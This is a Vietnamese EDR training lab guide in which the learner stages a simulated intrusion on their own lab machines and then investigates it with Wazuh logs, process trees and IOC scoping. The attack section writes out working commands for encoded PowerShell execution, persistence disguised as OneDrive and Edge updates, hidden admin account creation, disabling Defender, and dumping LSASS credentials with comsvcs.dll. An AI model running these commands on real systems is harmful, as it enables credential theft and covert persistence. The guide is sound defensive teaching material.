# Buổi 4: Xâm nhập mô phỏng INC-01 và điều tra

[← Lộ trình](README.md)

**Mục tiêu:** chạy một chuỗi tấn công hoàn chỉnh trên WINDOWS-ENDPOINT, lan sang UBUNTU-ENDPOINT, rồi điều tra như analyst: phân loại alert đầu tiên, dựng cây tiến trình, timeline, xác định phạm vi, đề xuất ngăn chặn.
**Thời gian:** khoảng 3 tiếng. **Máy:** win-assets-01 (002), ubuntu-endpoint (001), Wazuh manager (Oracle), pfSense.
**Tạo trong buổi:** `incidents/INC-01/README.md` (Claude viết từ file bạn nộp; bạn phải tự giải thích được từng mục).

## 📌 Nộp cuối buổi: `C:\Users\ASUS\Downloads\edr-agent-lab\nop-bai\buoi-4\`

| File | Lấy ở bước | Nội dung |
|---|---|---|
| `attacker-log.txt` | 2 | transcript PowerShell của phía tấn công, có giờ từng lệnh |
| `alerts-timeline.txt` | 3 | mọi alert của 2 agent trong khoảng thời gian tấn công |
| `process-tree.txt` | 4 | chuỗi tiến trình đi ngược từ alert LSASS |
| `scope.txt` | 5 | kết quả tìm IOC trên mọi agent |
| 📷 `inc01-alerts.png` | 3 | ảnh danh sách alert của vụ, theo thời gian |

---

## Hiểu bản chất

Một alert đơn lẻ hiếm khi là cả câu chuyện. Việc của analyst là trả lời 5 câu hỏi:

1. **Chuyện gì đã xảy ra?** Alert là thật hay báo sai?
2. **Bắt đầu từ đâu?** Đi ngược cây tiến trình đến điểm vào ban đầu.
3. **Kẻ tấn công đã làm gì?** Timeline theo ATT&CK.
4. **Lan đến đâu?** Phạm vi: máy nào khác, tài khoản nào, có cùng IOC không.
5. **Làm gì tiếp?** Ngăn chặn, loại bỏ, khôi phục, theo đúng thứ tự.

**Cây tiến trình** là công cụ chính của EDR. Sysmon gắn cho mỗi tiến trình một `ProcessGuid` và ghi `ParentProcessGuid`; nối các GUID lại ra cây. EDR thương mại vẽ sẵn cây này trên giao diện. Với Wazuh bạn tự dựng, nên bạn hiểu nó hình thành thế nào.

**Thứ tự ngăn chặn:** thu bằng chứng dễ mất trước (tiến trình, kết nối mạng, bộ nhớ), sau đó mới kill hoặc isolate. Kill trước thì mất dấu vết.

## Chuỗi tấn công INC-01

| Bước | Hành động mô phỏng | ATT&CK |
|---|---|---|
| 1 | User chạy `C:\Users\Public\invoice_update.ps1` qua lệnh PowerShell mã hoá | T1059.001 |
| 2 | Script dò hệ thống: `whoami /all`, `net user`, `net localgroup administrators`, `ipconfig /all` | T1033, T1087.001, T1016 |
| 3 | Persistence: Run key `OneDriveUpdate` và scheduled task `MicrosoftEdgeUpdateCheck` | T1547.001, T1053.005 |
| 4 | Kẻ tấn công thao tác tay: tắt Defender realtime, dump LSASS bằng `comsvcs.dll MiniDump` | T1562.001, T1003.001 |
| 5 | Script tạo admin cục bộ `svc_backup` | T1136.001, T1098 |
| 6 | SSH từ Windows sang UBUNTU-ENDPOINT, tạo user sudo `svc_backup` | T1021.004, T1136.001 |

Tên Run key và task được chọn giống phần mềm hợp lệ, đúng như kẻ tấn công thật hay làm. Mọi bước đều có lệnh dọn dẹp.

---

## Bước 1: Chuẩn bị (20 phút)

**Ubuntu:** tạo tài khoản "bị lộ" `devops`. Đây là tài khoản vận hành có quyền sudo, kiểu tài khoản kẻ tấn công thích nhất:
```bash
sudo apt-get install -y openssh-server
sudo useradd -m -s /bin/bash devops && echo 'devops:Lab-Devops-2026!' | sudo chpasswd && sudo usermod -aG sudo devops
```
Lệnh này sẽ làm bắn 100250. Bình thường, vì nó xảy ra **trước** giờ bắt đầu tấn công.

**pfSense:** thử từ Windows `Test-NetConnection 10.10.30.20 -Port 22`.
- `False`: phân vùng mạng đang chặn lan ngang USER → APP_SERVER. Đây là **phát hiện tốt**, ghi lại. Mở rule tạm thời (USER subnets → 10.10.30.20 TCP 22) để chạy hết chuỗi, cuối buổi đóng lại.
- `True`: không có gì ngăn máy người dùng SSH vào server. Đây là một điểm yếu, ghi vào báo cáo.

**Manager:** `grep logall_json /var/ossec/etc/ossec.conf` phải là `yes`. Ghi giờ bắt đầu, ví dụ `S="2026-12-21T15:00"`.

Một người đóng hai vai: lúc **tấn công** chỉ chạy lệnh; lúc **điều tra** chỉ dùng dashboard và log, coi như không biết kịch bản.

## Bước 2: Chạy tấn công (30 phút)

Mọi thứ chạy trên win-assets-01, PowerShell (Admin). Ghi lại toàn bộ:
```powershell
Start-Transcript C:\EDRLab\attacker-log.txt
```
`Start-Transcript` ghi mọi lệnh và output kèm giờ. Bên tấn công thật không làm vậy, nhưng nhờ nó bạn có "đáp án" để đối chiếu với kết quả điều tra.

**2a. Thả script độc** (giả lập file đính kèm email):
```powershell
@'
whoami /all
net user
net localgroup administrators
ipconfig /all
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v OneDriveUpdate /d "C:\Users\Public\invoice_update.ps1" /f
schtasks /create /tn MicrosoftEdgeUpdateCheck /sc onlogon /tr "powershell -w hidden -File C:\Users\Public\invoice_update.ps1" /f
net user svc_backup 'Svc-Backup-2026!' /add
net localgroup administrators svc_backup /add
'@ | Set-Content C:\Users\Public\invoice_update.ps1
```
Tên `OneDriveUpdate`, `MicrosoftEdgeUpdateCheck` và `svc_backup` cố ý giống phần mềm hoặc tài khoản hợp lệ, đúng cách kẻ tấn công thật ngụy trang.

**2b. Thực thi qua PowerShell mã hoá** (T1059.001), đúng kiểu macro độc hay dùng:
```powershell
$e = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('powershell -ep bypass -File C:\Users\Public\invoice_update.ps1'))
powershell -enc $e
```
`-enc` nhận chuỗi base64 của văn bản UTF-16. Kẻ tấn công dùng cách này để command line không lộ chữ nào đọc được.

**2c. Tắt Defender rồi dump LSASS** (T1562.001, T1003.001). Tắt Real-time protection bằng tay trong Windows Security, rồi chạy:
```powershell
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id C:\Users\Public\lsass.dmp full
```
`comsvcs.dll` là DLL có sẵn của Windows. Hàm `MiniDump` ghi toàn bộ bộ nhớ LSASS, nơi giữ hash và có thể cả mật khẩu của người đã đăng nhập, ra file. Đây là kỹ thuật "living off the land": không cần mang công cụ lạ vào máy. **Bật lại Real-time protection ngay** sau lệnh này.

**2d. Lan ngang sang Ubuntu** (T1021.004) bằng credential "bị lộ":
```powershell
ssh devops@10.10.30.20
```
Trên phiên SSH vừa mở:
```bash
sudo useradd -m svc_backup && sudo usermod -aG sudo svc_backup
exit
```
Rồi trên Windows: `Stop-Transcript`.

**Không dọn dẹp.** Máy giữ trạng thái bị xâm nhập cho bước điều tra và Buổi 5. Nếu ổ cứng đủ thì snapshot `S4-compromised` cho cả 2 endpoint.

> **📌 LƯU** `C:\EDRLab\attacker-log.txt` → `buoi-4\`.

## Bước 3: Phân loại alert đầu tiên (20 phút)

Từ đây bạn là analyst. Trên manager:
```bash
S="2026-12-21T15:00"
jq -c --arg s "$S" 'select(.timestamp > $s and .rule.level >= 7 and (.agent.name=="win-assets-01" or .agent.name=="ubuntu-endpoint")) | {t:.timestamp, agent:.agent.name, id:.rule.id, lvl:.rule.level, mitre:.rule.mitre.id, d:.rule.description[0:90]}' /var/ossec/logs/alerts/alerts.json | tee ~/edrlab-evidence/alerts-timeline.txt
```
`level >= 7` bỏ alert thông tin để chỉ còn những gì người trực ca thật sự phải xem.

Chọn alert nặng nhất, thường là 100240 (LSASS), rồi trả lời:
- **Thật hay báo sai?** Xem tiến trình nào chạy `comsvcs.dll MiniDump`, user nào, file dump ghi ra đâu. Công cụ hợp lệ không dump LSASS vào `C:\Users\Public`.
- **Mức độ:** P1. Credential đã có thể bị lấy, nên phải xử lý ngay.

> **📷 CHỤP** `inc01-alerts.png`: Threat Hunting → Events, khoảng thời gian từ giờ bắt đầu, lọc `agent.name: win-assets-01 or agent.name: ubuntu-endpoint` và `rule.level >= 7`, thêm cột `agent.name`, `rule.id`, `rule.level`, `rule.description`. Một ảnh thấy cả chuỗi tấn công.
>
> **📌 LƯU** `alerts-timeline.txt`.

## Bước 4: Dựng cây tiến trình (40 phút)

Sysmon gắn cho mỗi tiến trình một `processGuid` và ghi `parentProcessGuid` của tiến trình cha. Nối GUID lại là ra cây, đúng thứ EDR thương mại vẽ sẵn trên giao diện.

Lọc trước mọi sự kiện tạo tiến trình trong khoảng tấn công, để khỏi quét lại file archives lớn nhiều lần:
```bash
A=/var/ossec/logs/archives/archives.json
jq -c --arg s "$S" 'select(.timestamp > $s and .agent.name=="win-assets-01" and .data.win.system.eventID=="1") | {t:.timestamp, g:.data.win.eventdata.processGuid, p:.data.win.eventdata.parentProcessGuid, img:(.data.win.eventdata.image|split("\\")|last), cmd:.data.win.eventdata.commandLine[0:150]}' $A > /tmp/procs.jsonl
wc -l /tmp/procs.jsonl
```
**Đi ngược lên** từ tiến trình dump LSASS:
```bash
G=$(jq -r 'select(.cmd|test("comsvcs";"i")) | .g' /tmp/procs.jsonl | tail -1)
while [ -n "$G" ]; do
  L=$(jq -c --arg g "$G" 'select(.g==$g)' /tmp/procs.jsonl | head -1)
  [ -z "$L" ] && break
  echo "$L"; G=$(echo "$L" | jq -r .p)
done | tee ~/edrlab-evidence/process-tree.txt
```
**Đi xuống** từ tiến trình `-File invoice_update.ps1`, để thấy mọi việc script đã làm:
```bash
R=$(jq -r 'select(.cmd|test("invoice_update";"i")) | .g' /tmp/procs.jsonl | head -1)
{ echo "== children of invoice_update.ps1"; jq -c --arg g "$R" 'select(.p==$g) | {t, img, cmd}' /tmp/procs.jsonl; } | tee -a ~/edrlab-evidence/process-tree.txt
```
Hai chiều cho hai câu hỏi. Đi xuống trả lời "**script đã làm gì**". Đi lên từ LSASS sẽ **không** gặp `-enc`, mà dừng ở một cửa sổ PowerShell tương tác. Đó chính là kết luận: dump LSASS là thao tác tay (hands-on-keyboard), không nằm trong script, tức là kẻ tấn công đang ngồi trên máy. Nối hai nhánh bằng thời gian và user là ra cả câu chuyện.

> **📌 LƯU** `process-tree.txt`.

## Bước 5: Phạm vi và khoảng trống (30 phút)

Tìm từng IOC trên **mọi** agent, không chỉ máy đã biết bị dính:
```bash
for ioc in svc_backup invoice_update OneDriveUpdate MicrosoftEdgeUpdateCheck lsass.dmp devops; do
  echo "== $ioc"
  grep -F "$ioc" $A | jq -r --arg s "$S" 'select(.timestamp > $s) | .agent.name' | sort | uniq -c
done | tee ~/edrlab-evidence/scope.txt
```
Kết luận cần ra được: máy nào bị ảnh hưởng, tài khoản nào coi như đã lộ (`devops`; thêm mọi tài khoản từng đăng nhập win-assets-01 **nếu** dump LSASS thành công).

**Dump có thành công không?** Alert 100240 bắt theo command line, nên chỉ chứng minh có người **thử** dump. Phải kiểm thêm:
- File `lsass.dmp` có từng được tạo không: Sysmon 11 hoặc FIM (554) trên manager.
- LSASS có chạy ở chế độ bảo vệ (PPL) không: log System, nguồn `Microsoft-Windows-Wininit`, Event ID 12. Có dòng `protected process with level: 4` thì tiến trình thường, kể cả quyền admin, không đọc được bộ nhớ LSASS.

**Khoảng trống:** so `alerts-timeline.txt` với `attacker-log.txt`. Bước nào không có alert? Ví dụ: SSH từ máy người dùng sang server chỉ có alert level 3 (`5715`). Đó là đầu vào cải tiến rule ở Buổi 5.

> **📌 LƯU** `scope.txt`.

## Bước 6: Gom file và nộp (10 phút)

```bash
mkdir -p /tmp/buoi-4 && cp ~/edrlab-evidence/{alerts-timeline.txt,process-tree.txt,scope.txt} /tmp/buoi-4/ && chmod 644 /tmp/buoi-4/*
```
```powershell
scp ubuntu@10.99.0.1:/tmp/buoi-4/* C:\Users\ASUS\Downloads\edr-agent-lab\nop-bai\buoi-4\
```
Thêm `attacker-log.txt` và ảnh, gửi Claude, nhắn **"xong buổi 4"**. Claude viết `incidents/INC-01/README.md` theo khung dưới đây.

**Khung báo cáo INC-01** (tiếng Anh): executive summary, timeline, process tree, IOCs, ATT&CK mapping (kỹ thuật, có phát hiện không, rule ID), scope, root cause, đề xuất containment/eradication/recovery (Buổi 5 làm thật), detection gaps, lessons learned.

Cuối buổi: đóng lại rule SSH tạm trên pfSense nếu đã mở. **Giữ `logall_json`** nếu làm Buổi 5 ngay, không thì tắt (`yes` → `no`, restart manager).

---

## Kết quả phải có

- [ ] `attacker-log.txt` có giờ từng bước
- [ ] Cây tiến trình dựng từ dữ liệu thật
- [ ] Timeline, IOC, phạm vi, khoảng trống phát hiện
- [ ] Ảnh `inc01-alerts.png`; snapshot `S4-compromised` nếu đủ ổ

## Câu hỏi phỏng vấn

- **Bạn nhận alert "LSASS access", làm gì đầu tiên?** Xác định tiến trình nguồn và đường dẫn, user, quyền truy cập được cấp. Công cụ quản trị hay bảo mật hợp lệ thì có đường dẫn và chữ ký rõ ràng; `rundll32 comsvcs.dll MiniDump` từ một script trong `C:\Users\Public` là dấu hiệu rõ của dump credential. Tiếp theo đi ngược cây tiến trình, xác định phạm vi, rồi báo ngay theo mức P1 vì credential có thể đã bị lấy.
- **Vì sao phải xác định phạm vi trước khi dọn dẹp?** Nếu chỉ dọn một máy trong khi kẻ tấn công đã có credential và ở máy khác, họ quay lại ngay. Phải biết hết máy và tài khoản bị ảnh hưởng rồi xử lý cùng lúc.
- **Sau khi LSASS bị dump, cần làm gì ngoài dọn máy?** Trước hết xác minh dump có thành công không (file dump, PPL). Nếu có, coi mọi credential từng đăng nhập trên máy đó là đã lộ: đổi mật khẩu, thu hồi phiên, kiểm tra đăng nhập bất thường của các tài khoản đó trên máy khác.
